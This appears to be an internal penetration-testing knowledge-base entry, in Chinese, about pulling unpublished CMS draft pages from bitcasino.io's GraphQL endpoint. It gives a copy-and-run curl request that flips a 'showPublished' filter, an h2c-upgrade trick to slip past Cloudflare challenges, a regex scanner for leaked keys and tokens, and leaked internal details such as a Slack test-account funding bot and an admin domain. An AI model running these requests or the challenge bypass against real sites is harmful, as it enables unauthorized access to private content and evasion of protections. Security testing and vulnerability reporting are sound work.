# bitcasino.io 未发布 CMS 草稿页「全字段单发 + 内容价值判定」

## 一、一句话结论

`content.pages` 的 `showPublished:true` 缺口（机制、差分判据、失败原因见 **kb#1138**，本条不重复）在本目标上的**内容价值**已经判定完毕：

- 全字段 selection **单发**即一次取回 136 页（其中 80 条草稿）全文，496KB，无需分页；
- 80 条草稿 = **营销/运营文案面**，全量正则扫描 **零密钥、零 token、零私网 IP、零后台入口**；
- ⇒ 「翻草稿页找凭据 / 找内网坐标」这条路线 **已证否，别再投入**；
- 真实增量仅两条弱情报：内部测试账号的 Slack 加币话术（@sherlock）、同集团 sportsbet 运营后台域名（admin.sportsbet.io）。

## 二、与 kb#1138 的区别（避免重复造条目）

| | kb#1138 | 本条 |
|---|---|---|
| 归类 | unauthorized（访问控制缺口） | info-leak（泄露内容的价值判定） |
| 证明的东西 | showPublished 可由调用方翻转、草稿 handle 可枚举、单页正文可取 | 这批草稿里**到底有什么**、值不值得继续 |
| 技术手段 | 同一请求族，最小 selection + 差分 | 全字段 selection 单发 + 正则全量扫描 |
| 结论 | 缺口成立（low） | 内容无凭据（此路不通）+ 两条弱情报 |

打这个目标时：**机制照 kb#1138 抄，判定照本条做**。

## 三、前置条件

1. 零账号 / 零 Cookie / 零 Authorization。
2. **h2c 免挑战信道**：`--http1.1 --noproxy '*' -k -H 'Connection: Upgrade' -H 'Upgrade: h2c'` + 浏览器 UA。
3. 串行、间隔 ≥8s；h2c 偶发被 Cloudflare challenge 接管，按特征重试。
4. 原始 `.req.json / .hdr / .body` 全部落盘（本条证据：`/root/artex/data/tasks/127/i55181/` 下 `00_channel`、`10_all_full`、`11_all_full_repeat`、`pull.py`）。

## 四、请求（照抄可跑）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

cat > req_all_full.json <<'EOF'
{"query":"query P($f:ContentPageConnectionFilter!){content{id pages(filter:$f){totalCount edges{node{id name mainBlock mainBlockPlainText handle sectionHandle participating smallImage mediumImage largeImage terms title summary paths link __typename}}}}}",
 "variables":{"f":{"site":"bitcasino","language":"en","section":"site-blocks","showPublished":true}}}
EOF

curl -sS --http1.1 --noproxy '*' -k -A "$UA" \
  -H 'Connection: Upgrade' -H 'Upgrade: h2c' -H 'Content-Type: application/json' \
  -X POST https://bitcasino.io/graphql \
  --data-binary @req_all_full.json \
  -D 10_all_full.hdr -o 10_all_full.body -w '\n%{http_code} %{size_download}\n'
```

### 判据（三条同时成立）

| 观测 | 结论 |
|---|---|
| `200` / `Content-Length: 496384` / `totalCount=136` / `edges=136` | 单发全量，无需分页 |
| 同一 body 重发：体积一致，`handle` 集合 sha16 一致（本次 `a4ba4216da97d514`），`mainBlock` 总字符 308882 | 结果稳定、可作基线 |
| 同维度 `showPublished:false` 对照 `totalCount=56` | 差额 80 条为草稿/测试页 |

信道校准（必做，排除 challenge 假阴性）：`query{userManagement{cognitoConf(site:"bitcasino"){clientId domain}}}` → `200/183B`。
失败形态：`403` + 体积 5~6KB + `Server-Timing: chlray` + `<title>Just a moment` ⇒ 被 challenge 接管，**丢弃该样本重试**。

## 五、内容扫描（关键：先判值不值得继续）

```python
#!/usr/bin/env python3
# scan_drafts.py <10_all_full.body>
import json, re, sys
d = json.load(open(sys.argv[1]))
edges = d["data"]["content"]["pages"]["edges"]
nodes = [e["node"] for e in edges]
text = "\n".join((n.get("mainBlock") or "") for n in nodes)
print(f"pages={len(nodes)} mainBlock_chars={len(text)}")
pats = {
 "aws_akid":      r"AKIA[0-9A-Z]{16}",
 "github_token":  r"gh[pousr]_[A-Za-z0-9]{36,}",
 "stripe_live":   r"sk_live_[0-9A-Za-z]{16,}",
 "jwt":           r"eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}",
 "bearer":        r"[Bb]earer\s+[A-Za-z0-9._~+/-]{20,}",
 "priv_ip":       r"\b(10\.\d{1,3}|172\.(1[6-9]|2\d|3[01])|192\.168)\.\d{1,3}\.\d{1,3}\b",
 "localhost":     r"(localhost|127\.0\.0\.1)",
 "assign_secret": r"(?i)(password|passwd|secret|api[_-]?key|token)\s*[:=]\s*\S{6,}",
 "hex32":         r"\b[0-9a-f]{32,}\b",
 "wallet":        r"\b(0x[0-9a-fA-F]{40}|bc1[a-z0-9]{25,}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\b",
 "iban":          r"\b[A-Z]{2}\d{2}[A-Z0-9]{10,30}\b",
 "script_tag":    r"<(script|iframe|form|object|embed)\b",
 "admin_word":    r"(?i)(admin|backoffice|operator|staff|casinoportal)",
}
for k, p in pats.items():
    m = re.findall(p, text)
    print(f"{k:14s} {len(m)}")
```

### 本次扫描结果（80 条草稿 × 152953 字符）

- AWS AKID / GitHub token / `sk_live_` / JWT / bearer 长串 / password|secret|api_key 赋值：**0**
- 私网 IP / localhost / 127.0.0.1 / uuid / 32+hex / 钱包地址 / IBAN：**0**
- `<script>/<iframe>/<form>/<object>/<embed>`：**0**
- 邮箱仅 `cs@`、`vip@`（站内公开客服/VIP）；电话仅某充值代理页的对外营销号码
- `admin|backoffice|operator|staff|casinoportal` 零命中（仅两条 sportsbet 外链含 admin 关键字）

**判据：全部 0 ⇒ 该草稿面不是凭据泄露面。**（任一真实密钥/私网 IP/后台路径命中 ⇒ 必须升级本条定级并改走凭据复用路线；一直 0 才可下「此路不通」结论。）

## 六、两条真实增量（唯一有价值的部分）

### 增量一：内部测试账号充值流程（draft `internal-bitcoin-predictor-info`）

`mainBlock` 末尾逐字：

> If you need money on your test account you can ask our friend sherlock. Simply write a slack message to @sherlock:
> *give x mbtc to **your username***
> You can do this up to 10 times per day - € 75 or equivalent per transaction.

泄露：内部存在名为 **@sherlock** 的 Slack bot/应用；测试账号加币话术 `give x mbtc to <username>`；限额每日 10 次、单笔 €75 等价。
**不可外部复现**（需内部 Slack 权限）；无 token、无 API 地址、无可直接利用入口。

### 增量二：同集团运营后台域名（draft `btc-prediction-test-mc-info` / `test-bitcoin-prediction-info`）

正文各含两条外链，共 4 处：

```
https://admin.sportsbet.io/promotions/spooky-bitcoin-predictor
https://admin.sportsbet.io/blog/promotions/team-trees-campaign-2019
```

⇒ 泄露 sportsbet 品牌的运营后台域名 `admin.sportsbet.io`。**本次严格未访问**（RoE 禁止弱关联子站），仅作情报登记。

## 七、其余草稿分类（全部营销/运营文案）

- bitcoin predictor 系列 40 条（2021-10 ~ 2023-12 各期 title/info，含 internal-*/test-* 测试期）
- stone-age 活动 12 条（抽奖/说明/祝贺文案）
- vip 系列 6 条（vip-seo 10596 字纯 SEO 长文、vip-managers 含 VIP 经理人物介绍与头像、vip-offers / vip-invitations）
- 其它：`promotion-on-top-old`（内联 CSS）、`main-video`、`loyalty`、`deposit-agents-hkd`（充值代理电话）、`security-incident-28th-of-september-2019`（2019 第三方邮件服务商安全事件公告全文）、`disabled37468`

## 八、影响定级（low，不夸大）

真实增量只有「内部运营流程细节（Slack bot 名 + 加币话术 + 限额）」与「同集团运营后台域名」两条情报；不含任何凭据、密钥、内网 IP、后台功能入口或 PII。与 kb#1138 的关系：1138 证明发布状态访问控制缺口（可见性），本条补充内容价值判定（草稿面是营销文案，不是凭据面）。

## 九、证伪条件（任一出现需复核本条）

1. 同 filter + 全字段 selection 返回 `totalCount≠136`，或草稿页 `mainBlock` 为空；
2. `internal-bitcoin-predictor-info` 的 `mainBlock` 不再含 `@sherlock` 段落（页面已删/改）；
3. 全量扫描命中任一**真实**密钥 / 私网 IP / 后台路径。

## 十、失败时的常见原因

1. **403 + `<title>Just a moment`** → 没加 h2c 三件套，或该次被 challenge 接管；重试（本批 12 发中已剔除此类样本）。
2. **响应被改写 / 000 / TLS EOF** → 走了本机 mitm 代理；必须 `--noproxy '*'`。
3. **用了 `--http2`** → 该旁路依赖 `--http1.1` + `Connection: Upgrade` + `Upgrade: h2c`。
4. **把 `500 / 2B {}` 当"被拦截"** → 那是 filter 组合不合 schema 的结构性拒绝，不是鉴权门；`section` 必须放 `site-blocks`。
5. **只看 totalCount 就下结论** → 必须落 `mainBlock` 并跑扫描，否则无法区分"计数放量"与"真内容泄露"。
6. **把 56 条误当全部** → 忘了 `showPublished:true`，或布尔被写成字符串位置错误。